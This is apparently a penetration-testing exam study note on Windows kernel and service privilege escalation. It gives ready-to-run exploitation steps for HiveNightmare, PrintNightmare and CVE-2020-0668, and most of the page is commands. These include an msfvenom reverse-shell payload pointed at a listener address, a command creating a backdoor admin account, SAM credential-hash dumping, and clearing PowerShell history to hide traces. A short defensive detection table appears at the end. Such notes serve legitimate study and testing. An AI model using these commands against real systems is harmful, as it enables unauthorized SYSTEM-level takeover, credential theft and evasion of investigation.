# 🌽 16_Kernel
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Standard misconfigurations are patched, but the OS kernel or core services contain unpatched vulnerabilities.
>
> **FLOW:** ENUMERATE OS/PATCHES → MATCH CVE → TRANSFER EXPLOIT → EXECUTE → VERIFY SYSTEM
>
> **PRIMARY CHECKS:** `systeminfo`, `wmic qfe`, `Watson`, `Sherlock.ps1`, `HiveNightmare`
>
> **GOAL:** Leverage unpatched kernel or service vulnerabilities (e.g., PrintNightmare, HiveNightmare) to escalate to `NT AUTHORITY\SYSTEM`.

---

## 🎯 OBJECTIVE

Identify missing security updates on the target system and map them to known local privilege escalation (LPE) exploits. Kernel exploits bypass user-mode restrictions by executing code in ring 0, granting absolute control over the system.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Watson (.NET Exploit Suggester - Highly Recommended)
.\Watson.exe

# Sherlock.ps1 (PowerShell Exploit Suggester)
Import-Module .\Sherlock.ps1
Find-AllVulns

# WinPEAS (Includes basic kernel exploit suggestions)
.\winPEAS.exe quiet cmd
```

## Manual

### Patch & OS Enumeration

```cmd
# Get OS Version and Architecture
systeminfo | findstr /B "OS Name" "OS Version" "System Type"

# List installed patches (Quick Fix Engineering)
wmic qfe list brief
# OR in PowerShell:
Get-HotFix | Sort-Object InstalledOn -Descending
```

> [!CHECK]  
> **Look for:**
> - Older OS builds (Windows 7, Server 2008 R2, early Windows 10 builds).
> - Missing critical KBs (cross-reference with Exploit-DB or Microsoft Security Update Guide).
> - Specific vulnerable services running (e.g., Print Spooler).

---

# 🧭 02 — DECISION TREE

```text
                     STANDARD PRIVESC FAILED
                          │
                          ▼
                 Run Exploit Suggester
                 (Watson / Sherlock)
                          │
                          ▼
                 Vulnerabilities Found?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check Prereqs   Move to AD / Other
              (Services/Files)   Vectors
                    │
                    ▼
              Transfer Exploit
              (Compile if needed)
                    │
                    ▼
              Execute & Monitor
                    │
                    ▼
              Verify SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — HiveNightmare (CVE-2021-36934)

> [!WHEN]  
> Windows 10 (specific builds) where shadow copies exist and ACLs on registry hives are misconfigured.

### CHECK
```cmd
# Check if Users can read the SAM hive
icacls C:\Windows\System32\config\SAM
# Vulnerable if output contains: BUILTIN\Users:(I)(RX)
```

### EXPLOIT
```cmd
# Run the exploit (creates local copies of hives)
HiveNightmare.exe

# Transfer SAM, SYSTEM, and SECURITY files to attack machine
# Extract hashes locally:
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL
```

---

## Attack Vector 2 — PrintNightmare (CVE-2021-1675 / CVE-2021-34527)

> [!WHEN]  
> Print Spooler service is running and vulnerable to RPC driver installation abuse.

### CHECK
```cmd
# Verify Spooler is running
ls \\localhost\pipe\spoolss
# OR
Get-Service Spooler
```

### EXPLOIT
```powershell
# 1. Bypass execution policy
Set-ExecutionPolicy Bypass -Scope Process

# 2. Import and run the exploit (e.g., Caleb Stewart's or Cube0x0's PoC)
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare -NewUser "pwned" -NewPassword "P@ssw0rd123!" -DriverName "FakePrinter"

# 3. Verify new local admin
net localgroup administrators
```

---

## Attack Vector 3 — Service Tracing / Arbitrary File Move (CVE-2020-0668)

> [!WHEN]  
> Vulnerable Windows 10 builds with a startable third-party service running as SYSTEM (e.g., Mozilla Maintenance Service).

### EXPLOIT
```cmd
# 1. Generate malicious payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=4444 -f exe > malicious.exe

# 2. Execute the file move exploit to overwrite the service binary
CVE-2020-0668.exe C:\temp\malicious.exe "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# 3. Start the service to trigger the payload
net start MozillaMaintenance
```

> [!WARNING]  
> Kernel exploits can cause Blue Screens of Death (BSOD). Test in a safe manner if possible, and ensure the exploit matches the exact OS build.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Confirm identity and integrity level
whoami
whoami /groups | findstr "Mandatory Label"

# Access high-value targets
type C:\Users\Administrator\Desktop\flag.txt
```

> [!SUCCESS]  
> Output confirms `nt authority\system` or `High Mandatory Level`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kernel exploits are noisy and leave distinct artifacts. Reverting kernel-level changes is often impossible without a reboot, but user-level artifacts must be cleaned.

### Action
```cmd
# Remove created users (if PrintNightmare was used)
net user pwned /delete

# Delete dropped exploit binaries and hive copies
del HiveNightmare.exe
del SAM SYSTEM SECURITY
del malicious.exe

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
KERNEL EXPLOITS
│
├── Enumerate OS & Patches (systeminfo / wmic qfe)
├── Run Suggester (Watson / Sherlock)
├── Verify Prerequisites (Services, File Permissions)
├── Transfer & Compile Exploit
├── Execute Payload
└── Verify SYSTEM & Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|OS Info|`systeminfo \| findstr /B "OS Name" "OS Version"`|
|Patch List|`wmic qfe list brief`|
|Auto-Suggest|`.\Watson.exe` or `Find-AllVulns`|
|Check HiveNightmare|`icacls C:\Windows\System32\config\SAM`|
|Check Spooler|`ls \\localhost\pipe\spoolss`|
|PrintNightmare|`Invoke-Nightmare -NewUser "u" -NewPassword "p"`|
|Dump Hashes|`impacket-secretsdump -sam SAM -system SYSTEM LOCAL`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Missing Patches|Vulnerability scanners|Automated, enforced patch management|
|HiveNightmare|Event ID 4656 (Handle to object requested)|Ensure KB5004945+ is installed; Fix ACLs|
|PrintNightmare|Event ID 316 (PrintService); Driver installs|Disable Print Spooler if not needed; Patch|
|Kernel Exploit Exec|Event ID 4688 (Suspicious process creation)|Application Control (WDAC/AppLocker); PPL|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **100% patch compliance is a myth.** Even in modern environments, a single missed KB or a legacy service (like Print Spooler) can provide a direct path to SYSTEM. Always run an exploit suggester as a baseline check.

> [!TLDR]  
> **1. systeminfo → 2. Watson/Sherlock → 3. Verify Prereqs → 4. Execute Exploit → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

